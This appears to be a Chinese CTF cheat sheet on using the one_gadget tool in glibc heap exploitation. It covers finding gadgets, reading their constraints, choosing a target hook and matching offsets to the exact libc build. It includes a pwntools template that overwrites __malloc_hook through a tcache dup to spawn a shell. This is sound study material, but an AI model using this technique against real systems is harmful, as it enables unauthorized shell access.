# one_gadget 速查（查法 / 怎么选 / 为什么不同版本不一样）

> 用途：当你有 **任意写 libc 地址**（如 `__malloc_hook`、`__free_hook`、返回地址）时，不用拼 ROP 链，直接把一个 "现成的 execve('/bin/sh')" 地址写进去。
> 位置：Kali 已装 `/usr/local/bin/one_gadget`

---

## 一、one_gadget 是什么

libc 内部本来就有几处代码：执行到那里时寄存器/内存刚好满足 `execve("/bin/sh", argv, envp)` 的条件（多出现在 `do_system` 附近的内部实现里）。

**这些地址叫 one_gadget**：跳过去就自动 `execve("/bin/sh")`，不需要你控制 `rdi` 指向 `/bin/sh`，也不需要构造参数。

对比：

| 打法 | 需要什么 | 适用 |
|---|---|---|
| `system("/bin/sh")` | `rdi` 要指向字符串 | 能控制参数（如 `__free_hook` + chunk 内容） |
| **one_gadget** | 只要跳过去 + 满足 constraints | 只能控制跳转目标时（如 `__malloc_hook`） |

---

## 二、怎么查

```bash
one_gadget ./libc.so.6                # 默认：只列比较稳的
one_gadget -l 2 ./libc.so.6           # 列更多（更宽松，但不一定真能跳）
```

Kali 上已经装了。换机器要装：

```bash
sudo apt install ruby -y
sudo gem install one_gadget
```

---

## 三、输出怎么读

```
0x4f3c2 execve("/bin/sh", rsp+0x40, environ)
constraints:
  [rsp+0x40] == NULL || {[rsp+0x40], [rsp+0x48], ...} is a valid argv
```

- **地址**：`libc_base + 0x4f3c2`
- **argv**：这里用 `rsp+0x40` 当 argv 指针
- **constraints**：跳过去之前必须满足的条件，不满足就会崩或者没反应

---

## 四、怎么选（按使用场景）

| 注入点 | 选择思路 |
|---|---|
| **`__malloc_hook`** | 调用时 `rdi = 申请大小`，栈状态不确定 → **优先选只要求栈上某个位置为 NULL 的**（如 `[rsp+0x40] == NULL`） |
| **`__free_hook`** | 调用时 `rdi = 被 free 的指针` → 选不依赖 rdi 的 |
| **栈返回地址（ROP 结尾）** | 约束最容易满足，随便挑第一个通常就行 |

**务实做法：试错。**
1. 先选输出里的第一条
2. 打进去没拿到 shell（进程继续跑/崩）→ 换第二条
3. 都失败 → 换思路（`__free_hook = system` + `/bin/sh` chunk，或 FSOP）

---

## 五、最关键：版本必须对

**one_gadget 的偏移跟 libc 的具体小版本绑定，绝不能抄博客。**

真实案例（2026-11-30 children_tcache）：

| libc 版本 | one_gadget 偏移 |
|---|---|
| `2.27-3ubuntu1`（很多博客用的） | `0x4f322` |
| **`2.27-3ubuntu1.6`（本题实际）** | **`0x4f3c2`** |

用错的表现：`__malloc_hook` 已经写进去了，但 malloc 之后**没有任何反应**（进程继续跑），因为那个地址上不是有效的 gadget 入口。

**判断技巧**：写完 hook 后触发 malloc，如果进程正常继续（还能看到菜单）→ 说明跳过去后返回了，gadget 无效或约束不满足；如果直接 SIGSEGV → 可能是约束不满足。

---

## 六、实战模板（打 __malloc_hook）

```python
libc = ELF('./libc-2.27.so', checksec=False)
libc_base = leak - 0x3ebca0
malloc_hook = libc_base + libc.sym['__malloc_hook']
one_gadget  = libc_base + 0x4f3c2          # ← one_gadget ./libc-2.27.so 查出来的

# 假设已经 tcache dup 拿到两次同一块：
add(SB, p64(malloc_hook))    # 把下一个 fd 指向 __malloc_hook
add(SB, b'x')                # 消耗掉
add(SB, p64(one_gadget))     # 这次返回 __malloc_hook，写入 gadget
p.sendlineafter(b'Your choice: ', b'1')    # 触发 malloc -> execve("/bin/sh")
p.sendlineafter(b'Size:', b'0x30')
p.interactive()
```

> 写入时注意：**strcpy 会在末尾补 `\0`**，所以 `p64(one_gadget)` 的 6 个有效字节没问题（高位本来就是 0）。

---

## 七、什么时候不用 one_gadget

| 情况 | 原因 | 替代 |
|---|---|---|
| 有 2.34+ 的 libc | `__free_hook`/`__malloc_hook` 已被移除 | FSOP（`_IO_FILE` / `exit_funcs`） |
| 能控制 chunk 内容且 `free` 前不清空 | 更直接 | `__free_hook = system` + 内容写 `/bin/sh` |
| 需要更稳 | one_gadget 受约束影响 | 自己 ROP 链（注意 2.27 有 hook，ROP 更好写） |

---

## 八、一页小抄

```
查：one_gadget ./libc.so.6
用：libc_base + 输出里的偏移
选：优先 constraints 简单的；不生效就换下一个
铁律：永远用自己的 libc 跑，别抄版本号

实例：
  2.27-3ubuntu1   → 0x4f322（错）
  2.27-3ubuntu1.6 → 0x4f3c2（children_tcache 实测可用）
```
